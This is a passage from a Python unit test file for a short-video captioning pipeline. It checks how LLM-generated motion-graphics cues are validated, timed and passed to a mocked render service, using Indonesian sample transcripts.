        probe = subprocess.CompletedProcess(
            args=[], returncode=0,
            stdout=json.dumps({"streams": [{
                "width": 1080, "height": 1920, "avg_frame_rate": "30/1", "duration": "40"
            }]}),
        )
        plan = {"fontFamily": "Inter", "phrases": []}

        with patch.dict(os.environ, {"MOTION_GRAPHICS": motion_graphics}), \
                patch("subprocess.run", return_value=probe), \
                patch("urllib.request.urlopen", side_effect=fake_urlopen):
            with tempfile.TemporaryDirectory() as tmp:
                video = os.path.join(tmp, "job_clip_1.mp4")
                with open(video, "wb") as handle:
                    handle.write(b"0")
                dynamic_captions.render_multi_style(
                    video, plan, os.path.join(tmp, "out.mp4"), motion_cues=motion_cues
                )

        return captured["body"]

    def test_cues_reach_the_render_service_when_enabled(self):
        body = self._render([_cue()], motion_graphics="1")
        self.assertEqual(len(body["props"]["motionCues"]), 1)
        self.assertEqual(body["props"]["motionCues"][0]["template"], "stat_compare")

    def test_cues_are_dropped_when_motion_graphics_is_off(self):
        body = self._render([_cue()], motion_graphics="0")
        self.assertNotIn("motionCues", body["props"])


class Mode1AutoCueTests(unittest.TestCase):
    """Groq Mode 1 (auto_curate_hypit_clip) produces motion cues as well."""

    SEGMENTS = [
        {"start": 0.0, "end": 8.0, "text": "Banyak orang ngerasa fokus itu susah tapi solusinya gampang."},
        {"start": 8.0, "end": 20.0, "text": "Solusinya adalah pasang timer dua puluh lima menit tiap kerja."},
        {"start": 20.0, "end": 32.0, "text": "Habis itu breakdown tugas lu jadi langkah kecil yang nyata."},
    ]

    @staticmethod
    def _write_transcript(output_dir):
        payload = {
            "video_title": "Motion Cue Test",
            "target_clips": 1,
            "min_seconds": 20.0,
            "max_seconds": 30.0,
            "segments": Mode1AutoCueTests.SEGMENTS,
        }
        with open(os.path.join(output_dir, "agent_transcript_ready.json"), "w", encoding="utf-8") as handle:
            json.dump(payload, handle)

    def _curate(self, output_dir, captions):
        """Run the Mode 1 fallback with the Groq call mocked."""
        from hooks import watch_hook

        self._write_transcript(output_dir)
        with patch("services.marketing_campaign.generate_platform_captions_llm", return_value=captions) as groq:
            with patch.dict(os.environ, {"ENABLE_GROQ_MOTION_CUES": "1"}):
                watch_hook.auto_curate_hypit_clip(output_dir)

        with open(os.path.join(output_dir, "agent_clips_override.json"), encoding="utf-8") as handle:
            payload = json.load(handle)
        return payload, groq

    def test_valid_cue_from_groq_reaches_the_override(self):
        captions = {
            "viral_hook_text": "Fokus itu bisa dibiasain 💡",
            "video_title_for_youtube_short": "Timer 25 Menit #Shorts",
            "video_description_for_youtube": "Fokus kecil #Shorts",
            "video_description_for_tiktok": "Mulai dari timer",
            "video_description_for_instagram": "Breakdown tugas",
            "motion_cues": [{
                "template": "stat_compare",
                "mode": "cutaway",
                "start_offset": 9.0,
                "duration": 4.0,
                "anchor_phrase": "pasang timer dua puluh lima menit",
                "data": {"kicker": "FOKUS", "left_value": "25 menit", "right_value": "1 tugas"},
            }],
        }

        with tempfile.TemporaryDirectory() as tmp:
            payload, groq = self._curate(tmp, captions)

        clip = payload["shorts"][0]
        self.assertEqual(len(clip["motion_cues"]), 1)
        cue = clip["motion_cues"][0]
        self.assertEqual(cue["template"], "stat_compare")
        self.assertEqual(cue["mode"], "cutaway")
        self.assertEqual(cue["start_offset"], 9.0)
        self.assertEqual(cue["duration"], 4.0)
        self.assertEqual(cue["anchor_phrase"], "pasang timer dua puluh lima menit")
        self.assertEqual(cue["data"]["right_value"], "1 tugas")

        # The model got the clip-local clock, so it can place the cue.
        timeline = groq.call_args.kwargs["cue_timeline"]
        self.assertIn("[8.0-20.0]", timeline)
        self.assertTrue(groq.call_args.kwargs["motion_cues"])

    def test_broken_cues_are_dropped_and_the_clip_survives(self):
        captions = {
            "viral_hook_text": "Fokus itu bisa dibiasain 💡",
            "video_title_for_youtube_short": "Timer 25 Menit #Shorts",
            "motion_cues": [
                {"template": "hologram", "mode": "cutaway", "start_offset": 9.0, "duration": 4.0},
                {"template": "stat_compare", "mode": "cutaway", "start_offset": 12.0, "duration": 4.0},
                {"template": "stat_compare", "mode": "cutaway", "start_offset": 9.0, "duration": 4.0},
            ],
        }

        with tempfile.TemporaryDirectory() as tmp:
            payload, _ = self._curate(tmp, captions)

        clip = payload["shorts"][0]
        self.assertIn("start", clip)
        # Unknown template dropped, overlapping cue dropped, one survives.
        self.assertEqual(len(clip["motion_cues"]), 1)
        self.assertEqual(clip["motion_cues"][0]["start_offset"], 9.0)

    def test_a_cue_payload_that_is_not_a_list_is_ignored(self):
        captions = {
            "viral_hook_text": "Fokus itu bisa dibiasain 💡",
            "video_title_for_youtube_short": "Timer 25 Menit #Shorts",
            "motion_cues": "nope",
        }

        with tempfile.TemporaryDirectory() as tmp:
            payload, _ = self._curate(tmp, captions)

        clip = payload["shorts"][0]
        self.assertNotIn("motion_cues", clip)
        self.assertIn("start", clip)

    def test_env_flag_turns_the_cue_request_off(self):
        from hooks import watch_hook

        captions = {
            "viral_hook_text": "Fokus itu bisa dibiasain 💡",
            "video_title_for_youtube_short": "Timer 25 Menit #Shorts",
        }

        with tempfile.TemporaryDirectory() as tmp:
            self._write_transcript(tmp)
            with patch("services.marketing_campaign.generate_platform_captions_llm", return_value=captions) as groq:
                with patch.dict(os.environ, {"ENABLE_GROQ_MOTION_CUES": "0"}):
                    watch_hook.auto_curate_hypit_clip(tmp)

            with open(os.path.join(tmp, "agent_clips_override.json"), encoding="utf-8") as handle:
                payload = json.load(handle)

        self.assertFalse(groq.call_args.kwargs["motion_cues"])
        self.assertEqual(groq.call_args.kwargs["cue_timeline"], "")
        self.assertNotIn("motion_cues", payload["shorts"][0])

    def test_cue_timeline_uses_clip_relative_seconds(self):
        from hooks import watch_hook

        timeline = watch_hook.build_cue_timeline(
            [
                {"start": 100.0, "end": 108.0, "text": "Pertama"},
                {"start": 108.0, "end": 120.0, "text": "Kedua"},
                {"start": 500.0, "end": 520.0, "text": "Di luar klip"},
            ],
            100.0,
            120.0,
        )

        self.assertIn("[0.0-8.0] Pertama", timeline)
        self.assertIn("[8.0-20.0] Kedua", timeline)
        self.assertNotIn("Di luar klip", timeline)

    def test_cue_timeline_keeps_the_tail_of_a_dense_clip(self):
        from hooks import watch_hook

        segments = [
            {"start": float(i), "end": float(i + 1), "text": f"line{i}"}
            for i in range(20)
        ]
        timeline = watch_hook.build_cue_timeline(segments, 0.0, 20.0, limit=6)
        lines = timeline.splitlines()

        self.assertEqual(len(lines), 6)
        self.assertIn("line0", lines[0])
        self.assertIn("line19", lines[-1])


class GroqMotionCuePromptTests(unittest.TestCase):
    """The Groq call carries the cue contract and hands the cues back."""

    @staticmethod
    def _fake_client(groq_payload):
        captured = {}

        class FakeResponse:
            status_code = 200

            def json(self):
                return {"choices": [{"message": {"content": json.dumps(groq_payload)}}]}

        class FakeClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def post(self, url, headers=None, json=None):
                captured["payload"] = json
                captured["headers"] = headers
                return FakeResponse()

        return FakeClient, captured

    def test_prompt_asks_for_cues_and_the_parser_returns_them(self):
        from services import marketing_campaign

        groq_payload = {
            "viral_hook_text": "Hook 🔥",
            "video_title_for_youtube_short": "Title #Shorts",
            "motion_cues": [{
                "template": "kinetic_punch",
                "mode": "cutaway",
                "start_offset": 9.0,
                "duration": 4.0,
                "anchor_phrase": "pasang timer",
            }],
        }
        fake_client, captured = self._fake_client(groq_payload)

        with patch.dict(os.environ, {"GROQ_API_KEY": "test-key"}), \
                patch("httpx.Client", fake_client):
            captions = marketing_campaign.generate_platform_captions_llm(
                "Title", "Hook", transcript_text="spoken text",
                motion_cues=True, cue_timeline="[0.0-8.0] Halo",
            )

        system_prompt = captured["payload"]["messages"][0]["content"]
        user_prompt = captured["payload"]["messages"][1]["content"]
        self.assertIn("motion_cues", system_prompt)
        self.assertIn("anchor_phrase", system_prompt)
        self.assertIn("stat_compare", system_prompt)
        self.assertIn("[0.0-8.0] Halo", user_prompt)
        self.assertEqual(captions["motion_cues"], groq_payload["motion_cues"])

    def test_cue_request_is_left_out_when_not_asked_for(self):
        from services import marketing_campaign

        fake_client, captured = self._fake_client({"viral_hook_text": "Hook 🔥"})

        with patch.dict(os.environ, {"GROQ_API_KEY": "test-key"}), \
                patch("httpx.Client", fake_client):
            marketing_campaign.generate_platform_captions_llm("Title", "Hook")

        system_prompt = captured["payload"]["messages"][0]["content"]
        self.assertNotIn("motion_cues", system_prompt)
        self.assertNotIn("anchor_phrase", system_prompt)

    def test_prompt_cue_count_scales_with_the_clip_length(self):
        from services import marketing_campaign

        fake_client, captured = self._fake_client({"viral_hook_text": "Hook 🔥"})

        for clip_duration, expected in ((90.0, "Return 1-6 cues"), (30.0, "Return 1-2 cues")):
            with patch.dict(os.environ, {"GROQ_API_KEY": "test-key"}), \
                    patch("httpx.Client", fake_client):
                marketing_campaign.generate_platform_captions_llm(
                    "Title", "Hook", motion_cues=True,
                    cue_timeline="[0.0-8.0] Halo", cue_clip_duration=clip_duration,
                )
            system_prompt = captured["payload"]["messages"][0]["content"]
            self.assertIn(expected, system_prompt)


if __name__ == "__main__":
    unittest.main()
